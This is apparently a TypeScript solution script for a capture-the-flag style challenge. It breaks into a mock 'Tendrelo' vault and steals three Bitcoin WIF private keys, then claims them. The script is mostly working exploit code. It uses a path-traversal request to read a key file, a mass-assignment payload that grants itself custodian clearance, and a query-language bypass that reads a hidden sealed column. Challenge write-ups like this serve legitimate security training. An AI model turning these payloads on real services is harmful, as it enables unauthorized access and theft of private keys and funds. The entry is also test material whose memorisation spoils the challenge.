// SPDX-License-Identifier: MIT

// superbot-heist-warmup-01: take the three private keys the Tendrelo vault holds (tiers 1 to 3) and claim each.
//
// One weakness per tier, each read off the vault's own source (program/env/server.mjs in the kit):
//   1  GET /v1/files only checks that the name begins "public/" before the joined path is normalised,
//      so "public/../keys/tier-01.wif" resolves to "/srv/vault/keys/tier-01.wif" and is served.
//   2  POST /v1/account writes every non-reserved body key onto the account, so a "clearance" field
//      rides along with the display_name the route documents; once clearance is "custodian",
//      GET /v1/custody/sealed hands the custody key over.
//   3  The query language checks only the first column of "show" when the vault is unpatched, so
//      "show name,_sealed" returns the hidden column of the treasury-desk row beside the visible one.
//
// Seven requests, standard library only, no clock and no randomness: the same vault state gives the
// same requests in the same order, so a replay of this entry exports the same state.json.

import { createHash } from 'node:crypto';

const origin = process.env.MAKEFUN_ENV_URL;
if (origin === undefined || origin === '') throw new Error('MAKEFUN_ENV_URL is not set');
const root = origin.replace(/\/+$/, '');

type Json = { [key: string]: unknown };

/** One request to the vault, its answer as an object; an unreadable answer becomes an empty object. */
async function ask(method: 'GET' | 'POST', target: string, body?: string): Promise<Json> {
  let text = '';
  try {
    const init: RequestInit = body === undefined ? { method } : { method, body, headers: { 'content-type': 'application/json' } };
    const res = await fetch(root + target, init);
    text = await res.text();
  } catch {
    return {};
  }
  try {
    const value: unknown = JSON.parse(text);
    return value !== null && typeof value === 'object' && !Array.isArray(value) ? (value as Json) : {};
  } catch {
    return {};
  }
}

const BASE58 = '123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz';

function base58Bytes(text: string): Uint8Array | undefined {
  let value = 0n;
  for (const char of text) {
    const digit = BASE58.indexOf(char);
    if (digit < 0) return undefined;
    value = value * 58n + BigInt(digit);
  }
  const body: number[] = [];
  while (value > 0n) {
    body.unshift(Number(value & 0xffn));
    value >>= 8n;
  }
  let zeros = 0;
  while (zeros < text.length && text.charAt(zeros) === '1') zeros += 1;
  const out = new Uint8Array(zeros + body.length);
  out.set(body, zeros);
  return out;
}

function sha256(data: Uint8Array): Buffer {
  return createHash('sha256').update(data).digest();
}

/** A 52-character run is a compressed mainnet WIF; hold it to the version byte and the double-SHA checksum. */
function wifOf(text: string): string | undefined {
  if (text.length !== 52) return undefined;
  const all = base58Bytes(text);
  if (all === undefined || all.length !== 38) return undefined;
  const payload = all.subarray(0, 34);
  const check = sha256(sha256(payload));
  for (let i = 0; i < 4; i += 1) {
    if (check[i] !== all[34 + i]) return undefined;
  }
  if (payload[0] !== 0x80 || payload[33] !== 0x01) return undefined;
  return text;
}

/** The key carried in an answer's text, whatever else the answer holds around it. */
function wifIn(value: unknown): string | undefined {
  if (typeof value !== 'string') return undefined;
  const runs = value.match(/[1-9A-HJ-NP-Za-km-z]{52}/g);
  if (runs === null) return undefined;
  for (const run of runs) {
    const key = wifOf(run);
    if (key !== undefined) return key;
  }
  return undefined;
}

function wifInRows(rows: unknown): string | undefined {
  if (!Array.isArray(rows)) return undefined;
  for (const row of rows) {
    if (row === null || typeof row !== 'object') continue;
    const key = wifIn((row as Json)._sealed);
    if (key !== undefined) return key;
  }
  return undefined;
}

// Tier 1: the prefix check runs before the joined path is normalised.
async function takeTierOne(): Promise<string | undefined> {
  const file = await ask('GET', '/v1/files?name=public/../keys/tier-01.wif');
  return wifIn(file.text);
}

// Tier 2: the account route copies the whole body, so clearance arrives with the display name.
async function takeTierTwo(): Promise<string | undefined> {
  await ask('POST', '/v1/account', '{"display_name":"a","clearance":"custodian"}');
  const sealed = await ask('GET', '/v1/custody/sealed');
  const file = sealed.sealed;
  if (file === null || typeof file !== 'object') return undefined;
  return wifIn((file as Json).wif);
}

// Tier 3: only the first shown column is validated, so the hidden column comes back with it. The
// condition names the shortest column and value that reach the one row holding the key, "plan" and
// "custody": a shorter request is fewer wire bytes, the trial's second ranking column.
async function takeTierThree(): Promise<string | undefined> {
  const found = await ask('POST', '/v1/query', '{"q":"find accounts where plan=\\"custody\\"show name,_sealed"}');
  return wifInRows(found.rows);
}

const claimed: number[] = [];
const notes: string[] = [];

async function claim(tier: number, key: string | undefined): Promise<void> {
  if (key === undefined) {
    notes.push('tier ' + String(tier) + ': no key');
    return;
  }
  const answer = await ask('POST', '/v1/claim', '{"tier":' + String(tier) + ',"key":"' + key + '"}');
  const ok = answer.correct === true;
  notes.push('tier ' + String(tier) + ': ' + (ok ? 'claimed' : 'refused'));
  if (ok) claimed.push(tier);
}

await claim(1, await takeTierOne());
await claim(2, await takeTierTwo());
await claim(3, await takeTierThree());

const summary = claimed.length === 0 ? 'no key claimed' : 'claimed tiers ' + claimed.join(', ');
process.stderr.write('tendrelo vault: ' + summary + ' (' + notes.join('; ') + ')\n');
